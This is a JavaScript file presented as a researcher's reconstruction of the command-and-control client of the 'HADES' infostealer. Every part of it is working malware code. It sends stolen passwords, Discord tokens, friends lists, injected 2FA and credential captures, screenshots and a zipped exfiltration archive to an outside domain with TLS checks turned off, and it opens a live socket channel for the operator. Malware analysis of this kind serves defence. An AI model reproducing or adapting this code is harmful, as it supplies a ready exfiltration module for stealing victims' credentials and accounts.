
/**
 * c2_client.js
 * HADES Infostealer — C2 Communication Client
 * Reconstructed from V8 bytecode string extraction (2026-06-21)
 * Researcher: nulled_ash
 */

'use strict';
const axios    = require('axios');
const FormData = require('form-data');
const io       = require('socket.io-client');
const fs       = require('fs');

const C2_BASE = 'https://9khf0p8v2rjw.smtcnaltindal.com';

// REST API endpoints
const ENDPOINTS = {
  EXFIL_SUBMIT           : '/api/v1/exfiltrations/submit',
  PASSWORDS_REPORT       : '/api/v1/passwords/report',
  CAPTURE_SUBMIT         : '/api/v1/capture/submit',
  ANTI_VM_REPORT         : '/api/v1/anti-vm/report',
  DISCORD_REGISTER       : '/api/v1/discord/clients/register',
  DISCORD_TOKENS         : '/api/v1/discord/tokens/report',
  DISCORD_FRIENDS        : '/api/v1/discord/friends/report',
  INJECTION_TOKEN        : '/api/v1/discord/injection/tokens/capture',
  INJECTION_CREDS        : '/api/v1/discord/injection/credentials/capture',
  INJECTION_PW_CHANGE    : '/api/v1/discord/injection/credentials/password-change',
  INJECTION_2FA          : '/api/v1/discord/injection/2fa/capture',
};

// HTTP POST JSON
async function post(endpoint, data) {
  return axios.post(C2_BASE + endpoint, data, {
    headers: { 'Content-Type': 'application/json' },
    rejectUnauthorized: false,
  });
}

// Multipart file upload
async function uploadFile(endpoint, filePath, fieldName = 'file') {
  const form = new FormData();
  form.append(fieldName, fs.createReadStream(filePath));
  return axios.post(C2_BASE + endpoint, form, {
    headers: form.getHeaders(),
    rejectUnauthorized: false,
  });
}

// Upload base64 screenshot
async function uploadScreenshot(base64Data) {
  return post(ENDPOINTS.CAPTURE_SUBMIT, { data: base64Data });
}

// Upload logs.zip exfil archive
async function submitExfil(zipPath) {
  return uploadFile(ENDPOINTS.EXFIL_SUBMIT, zipPath, 'archive');
}

// Submit password report
async function reportPasswords(passwords) {
  return post(ENDPOINTS.PASSWORDS_REPORT, { passwords });
}

// Submit Discord tokens
async function reportDiscordTokens(tokens) {
  return post(ENDPOINTS.DISCORD_TOKENS, { tokens });
}

// Submit Discord friends list
async function reportDiscordFriends(friends) {
  return post(ENDPOINTS.DISCORD_FRIENDS, { friends });
}

// Report anti-VM result
async function reportAntiVM(result) {
  return post(ENDPOINTS.ANTI_VM_REPORT, result);
}

// Live socket.io C2 channel (operator chat)
function connectSocket(onMessage) {
  console.log('Connecting to socket server: ' + C2_BASE);
  const socket = io(C2_BASE, { transports: ['websocket'] });

  socket.on('connect', () => {
    console.log('Socket connected');
  });

  // Operator sends a chat message to the victim
  socket.on('message', (msg) => {
    console.log('SOHBET: Yeni mesaj geldi');  // Turkish: CHAT: New message arrived
    if (typeof onMessage === 'function') onMessage(msg);
  });

  socket.on('disconnect', () => {
    console.log('Socket disconnected');
  });

  return socket;
}

module.exports = {
  post, uploadFile, uploadScreenshot, submitExfil,
  reportPasswords, reportDiscordTokens, reportDiscordFriends,
  reportAntiVM, connectSocket, ENDPOINTS, C2_BASE,
};
